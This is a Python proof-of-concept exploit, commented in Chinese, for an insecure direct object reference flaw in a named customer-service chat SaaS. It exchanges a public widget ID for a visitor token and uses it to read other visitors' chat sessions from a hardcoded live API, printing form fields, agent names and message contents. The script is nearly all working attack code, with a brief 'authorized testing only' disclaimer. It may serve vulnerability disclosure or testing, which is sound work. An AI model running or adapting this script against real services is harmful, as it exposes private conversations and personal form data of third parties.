#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
vivai 客服 SaaS 访客会话越权（IDOR）复现
=========================================
现象：GET /api/chat-sessions/{chatSessionId}/pending-messages 与 /session-state
      只校验 visitor JWT 有效性，不校验 token 是否属于该会话。
      任意匿名者可凭公开 widgetUid 换票，再读他人会话全量事件。

依赖：pip install requests
用法：
  python vivai_chat_session_idor.py \
      --uid <widgetUid> --origin https://<tenant-host> \
      --session <chatSessionId> [--session <chatSessionId2>]

仅用于授权测试。
"""
import argparse
import json
import sys

import requests

BASE = "https://be.live.vivai.space"


def client_authorize(uid, origin, s):
    """公开 widgetUid -> visitor JWT（无需账号）"""
    r = s.post(
        f"{BASE}/api/client-authorize/",
        json={"uid": uid},
        headers={"Origin": origin, "Content-Type": "application/json"},
        timeout=20,
    )
    r.raise_for_status()
    return r.json()["authorizeToken"]


def read_pending(s, token, sid, origin):
    h = {"Origin": origin}
    if token:
        h["Authorization"] = f"Bearer {token}"
    return s.get(f"{BASE}/api/chat-sessions/{sid}/pending-messages",
                 headers=h, timeout=20)


def read_state(s, token, sid, origin):
    h = {"Origin": origin}
    if token:
        h["Authorization"] = f"Bearer {token}"
    return s.get(f"{BASE}/api/chat-sessions/{sid}/session-state",
                 headers=h, timeout=20)


def summarize(text):
    """从事件数组里挑出关键证据"""
    try:
        ev = json.loads(text)
    except Exception:
        return text[:300]
    out = []
    for e in ev if isinstance(ev, list) else []:
        t = e.get("type")
        if t == "FilledForm":
            p = e.get("payload") or "{}"
            try:
                p = json.loads(p)
            except Exception:
                pass
            out.append(f"FilledForm(fields={p.get('fields')})")
        elif t == "ChatPlacedQueue":
            a = e.get("assignedAgent") or {}
            out.append(f"ChatPlacedQueue(agent={a.get('name')}, assignmentId={a.get('assignmentId')})")
        elif t in ("AgentMessage", "VisitorMessage", "WelcomeMessage"):
            out.append(f"{t}({str(e.get('payload'))[:80]})")
    return "; ".join(out) or f"{len(ev)} events"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--uid", required=True, help="公开 widgetUid")
    ap.add_argument("--origin", required=True, help="如 https://<tenant-host>")
    ap.add_argument("--session", action="append", required=True,
                    help="目标 chatSessionId（GUID），可多次")
    ap.add_argument("--proxy", default=None, help="可选，如 http://127.0.0.1:7890")
    a = ap.parse_args()

    s = requests.Session()
    if a.proxy:
        s.proxies = {"http": a.proxy, "https": a.proxy}

    tokens = [client_authorize(a.uid, a.origin, s) for _ in range(2)]
    print(f"[+] 已签发 {len(tokens)} 枚独立 visitor JWT（均无账号）")

    ok = True
    for i, sid in enumerate(a.session):
        # 阴性对照：无 token
        r0 = read_pending(s, None, sid, a.origin)
        print(f"[ctrl] no-token {sid} -> {r0.status_code} ({len(r0.content)}B)")
        # 正向：两枚 token 交叉读
        for ti, tok in enumerate(tokens):
            r = read_pending(s, tok, sid, a.origin)
            print(f"[+] token#{ti} pending {sid} -> {r.status_code} ({len(r.content)}B)")
            if r.status_code == 200 and r.content.strip() not in (b"", b"[]"):
                print(f"    {summarize(r.text)}")
            else:
                ok = False
            rs = read_state(s, tok, sid, a.origin)
            print(f"[+] token#{ti} state   {sid} -> {rs.status_code} ({len(rs.content)}B) {rs.text[:120]}")

    print("\n[结论] " + ("越权成立：合法 visitor JWT 可读非本 token 会话" if ok
                        else "未取到他人会话事件，可能已修复或 chatSessionId 无效"))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())